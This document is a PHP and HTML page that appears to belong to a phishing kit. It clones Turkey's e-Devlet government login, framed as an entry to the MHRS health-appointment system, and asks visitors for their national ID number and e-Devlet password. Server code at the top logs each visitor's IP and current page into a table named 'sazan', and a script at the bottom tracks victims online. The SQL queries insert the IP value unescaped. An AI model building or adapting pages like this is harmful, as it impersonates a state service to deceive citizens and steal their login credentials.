<?php
include "../header.php";

// Online durumu güncelle
try {
    $check = $db->query("SELECT * FROM sazan WHERE ip = '{$ip}'")->fetch(PDO::FETCH_ASSOC);
    if ($check) {
        $db->query("UPDATE sazan SET now = 'e-Devlet Giriş', lastOnline = '$timex' WHERE ip = '{$ip}'");
    }
    
    // ips tablosunu güncelle
    $ipsCheck = $db->query("SELECT * FROM ips WHERE ipAddress = '$ip'")->fetch(PDO::FETCH_ASSOC);
    if($ipsCheck) {
        $db->query("UPDATE ips SET lastOnline = '$timex' WHERE ipAddress = '$ip'");
    } else {
        $db->query("INSERT INTO ips (ipAddress, lastOnline) VALUES ('$ip', '$timex')");
    }
} catch (Exception $e) {
    // Hata durumunda devam et
}

// Form gönderildiğinde - Sadece yönlendirme yap, kayıt yapma
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['tridField']) && isset($_POST['egpField'])) {
    $tckimlik = trim($_POST['tridField']);
    $sifre = $_POST['egpField'];

    // TC Kimlik ve şifre boş değilse sadece yönlendir
    if (!empty($tckimlik) && !empty($sifre)) {
        header('Location: ../anasayfa.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="tr" data-theme="">
   
<!-- Mirrored from 575727513223.click/Giris/gir by HTTrack Website Copier/3.x [XR&CO'2014], Mon, 26 Jan 2026 15:05:50 GMT -->
<!-- Added by HTTrack --><meta http-equiv="content-type" content="text/html;charset=UTF-8" /><!-- /Added by HTTrack -->
<head>
      <meta charset="UTF-8">
      <meta http-equiv="X-UA-Compatible" content="IE=edge">
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <meta name="msapplication-TileColor" content="#FFFFFF">
      <link rel="icon" type="image/png" href="../assets/images/rwbTpwCxdeRp.png" sizes="196x196">
      <title>e-Devlet Kapısı</title>
      <link rel="stylesheet" href="../assets/css/4h5TYC8BFIZa.css">
      <script src="../assets/js/jquery.min.js"></script>
   </head>
   <body data-lang="tr_TR.UTF-8">
      <div class="wrapper">
         <div class="container">
            <header class="header">
               <h1>Türkiye Cumhuriyeti Vatandaş Kimlik Doğrulama Sistemi Giriş Ekranı
               </h1>
               <div class="logo"><a href="gir.php"> <img src="../assets/images/jqtBDJVyKgcO.png" alt="Türkiye Cumhuriyeti Vatandaş Kimlik Doğrulama Sistemi Giriş Ekranı"> </a>
               </div>
               <div class="referrerApp">
                  <img alt="" src="../assets/images/31d110a0-f322-11e4-b939-0800200c9a66.png" aria-hidden="true" width="165" height="40">
                  <p>Merkezi Hekim Randevu Sistemi (MHRS)</p>
                  <span>https://mhrs.gov.tr/api/vatandas/edevlet</span>
               </div>
            </header>
            <h2 class="visuallyhidden">Giriş Seçenekleri</h2>
            <nav>
               <div class="menu">
                  <ul>
                     <li><a href="javascript:void(0)">e-Devlet Şifresi
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">Elektronik İmza
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">İnternet Bankacılığı
                        </a>
                     </li>
                     <li class="submenu-dropdown">
                        <button type="button" id="other_logins_btn" aria-expanded="false" aria-controls="other_logins_menu" aria-haspopup="true">Diğer Yöntemler</button>
                        <ul class="menu-dropdown-list submenu" aria-label="Diğer Yöntemler" id="other_logins_menu">
                           <li><a href="javascript:void(0)">Mobil İmza
                              </a>
                           </li>
                           <li><a href="javascript:void(0)">T.C. Kimlik Kartı
                              </a>
                           </li>
                           <li><a href="javascript:void(0)">Z-Anahtar
                              </a>
                           </li>
                        </ul>
                     </li>
                  </ul>
               </div>
               <div id="menu_dropdown_wrapper" class="menu-dropdown-wrapper">
                  <button id="login_type_btn" class="selected" aria-controls="login_type_list" aria-expanded="false">
                  <span class="visuallyhidden">Seçili Doğrulama Yöntemi</span>
                  e-Devlet Şifresi
                  </button>
                  <ul id="login_type_list" class="menu-dropdown-list" aria-label="Diğer Doğrulama Yöntemlerinden Birini Seçin">
                     <li><a href="javascript:void(0)">e-Devlet Şifresi
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">Elektronik İmza
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">İnternet Bankacılığı
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">Mobil İmza
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">T.C. Kimlik Kartı
                        </a>
                     </li>
                     <li><a href="javascript:void(0)">Z-Anahtar
                        </a>
                     </li>
                  </ul>
               </div>
            </nav>
            <main>
               <section>
                  <div class="content">
                     <p>
                        T.C. Kimlik Numaranızı ve e-Devlet Şifrenizi kullanarak kimliğiniz doğrulandıktan sonra işleminize kaldığınız yerden devam edebilirsiniz.
                        <a id="pass_detail_btn" href="javascript:void(0)" aria-haspopup="true">e-Devlet Şifresi Nedir, Nasıl Alınır?
                        </a>
                     </p>
                     <div class="alert warning">
                        <div class="alert-icon"><i class="edkicon-info"></i></div>
                        <p>Merkezi Hekim Randevu Sistemi'ne (<strong>MHRS</strong>) giriş yapabilmek için e-Devlet Kapısı <strong>iki aşamalı giriş özelliğinin açık olması gerekmektedir.</strong> Lütfen e-Devlet Kapısı <strong>Şifre ve Güvenlik Ayarlarım</strong> sayfasında yer alan "İki Aşamalı Giriş İşlemleri" isimli işlem menüsü aracılığıyla iki aşamalı giriş özelliğini <strong>aktif</strong> ediniz.
                        </p>
                     </div>
                     <form method="post" id="loginForm" name="sifreGirisForm" autocomplete="off" action="">
                        <fieldset>
                           <legend class="visuallyhidden">e-Devlet Şifresi İle Giriş
                           </legend>
                           <div class="form-row required ">
                              <label for="tridField" class="enforced">T.C. Kimlik No
                              </label>
                              <input type="hidden" name="encTridField" id="encTridField" value="">
                              <div class="form-field fieldGroup">
                                 <button type="button" class="btn-action  hide-tck" title="Yazarken Gizle">
                                 <i class="edkicon-visible"></i>
                                 <i class="edkicon-visible-off"></i>
                                 </button>
                                 <input name="tridField" type="tel" e-validate="tck" class="form-control" id="tridField" value="" autocomplete="off" minlength="11" maxlength="11" pattern="[0-9]{11}" title="Kimlik numaranız 11 adet rakamdan oluşmalıdır" aria-label="T. C. Kimlik Numaranızı Girin" required="" oninput="this.value = this.value.replace(/[^0-9]/g, '').slice(0, 11)">
                                 <div class="keyboard-content" aria-hidden="true">
                                    <button type="button" tabindex="-1" class="btn-action keyboard-pass virtualKeypad" title="T.C. Kimlik No Sanal Klavye">
                                    <i class="edkicon-keyboard"></i>
                                    </button>
                                 </div>
                              </div>
                           </div>
                           <div class="form-row ">
                              <label for="egpField" class="enforced">e-Devlet Şifresi
                              </label>
                              <div class="form-field fieldGroup">
                                 <input name="egpField" id="egpField" type="password" class="form-control" autocomplete="off" aria-label="e-Devlet Şifrenizi Girin" required="" aria-describedby="passwordFormNote">
                                 <div class="keyboard-content" aria-hidden="true">
                                    <button type="button" tabindex="-1" class="btn-action keyboard-pass virtualKeyboard" title="e-Devlet Şifresi Sanal Klavye" aria-hidden="true">
                                    <i class="edkicon-keyboard"></i>
                                    </button>
                                 </div>
                                 <input type="hidden" name="encEgpField" id="encEgpField" value="">
                                 <span class="form-warning hide capsWarning">
                                 <strong>Dikkat:</strong> Üst Karakter (
                                 ⇪Caps Lock) tuşunuz açık.
                                 </span>
                                 <span id="passwordFormNote" class="form-note" title="Şifre yenileme">
                                 * e-Devlet
                                 <a id="pass_help_btn" href="javascript:void(0)" aria-haspopup="true">
                                 şifrenizi unutmanız durumunda
                                 </a>
                                 doğruladığınız cep telefonunuzdan yenileme işlemi yapabilirsiniz.<br>
                                 </span>
                              </div>
                           </div>
                           <div class="form-row  end-item">
                              <a href="javascript:void(0)" class="forgot-pass">Şifremi Unuttum
                              </a>
                           </div>
                           <div class="loading-content hide">
                              <div class="loading">
                              </div>
                              <span class="loader-info">İşleminiz devam ediyor. Lütfen bekleyiniz...</span>
                           </div>
                           <div class="form-row center-item">
                              <button onclick="location.href='../index.php';" type="button" class="btn btn-cancel" name="cancelButton" value="İptal">İptal</button>
                              <button class="btn btn-send" name="submitButton" type="submit" value="Giriş Yap">Giriş Yap</button>
                           </div>
                        </fieldset>
                     </form>
                  </div>
               </section>
               <template id="modalDescSifreGiris" style="display:none">
                  <div>
                     <p>e-Devlet şifrenizi şahsen başvuru ile yurt içinde PTT işyerleri ile yetkili acentelerinden ve Türksat Kablo Ofislerinden yurt dışında ise Dışişleri Bakanlığı'na bağlı elçilik ve konsolosluklardan temin edebilirsiniz.
                     </p>
                     <h3>Şifrenizi unutmanız durumunda e-Devlet Kapısı'nda doğruladığınız telefon numaranız ile şifrenizi yenileyebilirsiniz.
                     </h3>
                     <p>e-Devlet Kapısı kayıtlı kullanıcısıysanız ve şifrenizle giriş yaptıktan sonra "Profilim" alanında bulunan iletişim bilgileri kısmına cep telefonunuzu kaydettiyseniz ya da cep telefonunuzu veya hem cep telefonunuzu hem de e-posta adresinizi e-Devlet Kapısında doğruladıysanız şifre yenileme hizmetinden yararlanarak yeniden şifre temin edebilirsiniz. Bununla birlikte, mobil imza, elektronik imza, yeni T.C. kimlik kartı veya internet bankacılığı kullanıyorsanız, e-Devlet Kapısına bunlardan biri ile giriş yaptıktan sonra da şifre oluşturabilirsiniz.
                     </p>
                     <p>e-Devlet şifresi yurt dışında Elçilik ve Konsolosluklardan ücretsiz olarak temin edilebilmektedir.
                     </p>
                  </div>
               </template>
            </main>
         </div>
      </div>
      <footer class="footer-fixed" role="contentinfo">
         <span class="copyright">
         <img src="../assets/images/jKD6ksvV26WV.png" class="footer-logo" alt="T.C. Cumhurbaşkanlığı Dijital Dönüşüm Ofisi Başkanlığı" height="24">
         <img src="../assets/images/gOTRzYStZ03V.png" class="footer-logo" alt="Türksat" style="height: 16px; margin-bottom: 5px;">
         © 2025, Ankara - Tüm Hakları Saklıdır</span>
         <ul>
            <li>
               <a id="gizlilik_btn" href="javascript:void(0)" aria-haspopup="true">Gizlilik ve Güvenlik
               </a>
            </li>
            <li>
               <a href="javascript:void(0)">Hızlı Çözüm Merkezi
               </a>
            </li>
         </ul>
         <template id="modalDescFooter" style="display:none">
            <div>
               <p>e-Devlet Kapısı çalışanları hiçbir zaman size şifrenizi sormayacaktır. Şifrenizi e-Devlet Kapısı giriş ekranları haricinde hiçbir yere kaydetmeyiniz. Tarayıcı uygulaması (Internet Explorer, Firefox, Safari ve benzeri uygulamaların) şifre kaydetme opsiyonlarını kapalı tutunuz. Ayrıca hiçbir zaman kişisel bilgileriniz veya şifreniz e-posta yolu ile sizlere sorulmayacaktır. Unutmayınız ki zararlı uygulamaların ve virüslerin büyük çoğunluğu e-posta yolu ile yayılmaktadır. Bu sebeple göndericisini tanımadığınız veya şüpheli e-postaları okumadan siliniz.</p>
               <p>e-Devlet Kapısı sistemi, güvenlik amaçlı olarak elektronik sertifika kullanmaktadır. Erişiminizin güvenli olup olmadığını adres çubuğunda yer alan adresin http değil https ile başlamasından ve tarayıcı uygulamasındaki kilit resminden anlayabilirsiniz.</p>
            </div>
         </template>
      </footer>
      <script id="info_js" data-static-version="1.9.5" src="../assets/js/PtKueAnvnLlQ.js"></script>
      <script src="../assets/js/05QqLF6Mplw2.js" type="text/javascript"></script>
      <script src="../assets/js/3GhJznnsLAWG.js"></script>
      <script type="text/javascript">
         $("#gizlilik_btn").on("click", function () {
             edl.use(
                 "edModal", {
                     title: "Gizlilik ve Güvenlik",
                     desc: document.getElementById("modalDescFooter").innerHTML,
                     buttons: ["Kapat"]
                 }
             );
         });
      </script>
      <script type="text/javascript">
         $("#pass_detail_btn").on("click", function () {
             getInfoModal();
         });
         
         $("#pass_help_btn").on("click", function () {
             getInfoModal();
         });
         
         function getInfoModal() {
             edl.use(
                 "edModal", {
                     title: "e-Devlet Şifresi",
                     desc: document.getElementById("modalDescSifreGiris").innerHTML,
                     buttons: ["Kapat"]
                 }
             );
         }
      </script>
      
      <!-- Online Takip Sistemi -->
      <script>
         var userIP = '<?php echo $ip; ?>';
      </script>
      <script src="../assets/js/online-takip.js"></script>
      
   <script defer src="https://static.cloudflareinsights.com/beacon.min.js/vcd15cbe7772f49c399c6a5babf22c1241717689176015" integrity="sha512-ZpsOmlRQV6y907TI0dKBHq9Md29nnaEIPlkf84rnaERnq6zvWvPUqr2ft8M1aS28oN72PdrCzSjY4U6VaAw1EQ==" data-cf-beacon='{"version":"2024.11.0","token":"31723148fc9d4720b5422e59736cb1b3","r":1,"server_timing":{"name":{"cfCacheStatus":true,"cfEdge":true,"cfExtPri":true,"cfL4":true,"cfOrigin":true,"cfSpeedBrain":true},"location_startswith":null}}' crossorigin="anonymous"></script>
</body>
</html>
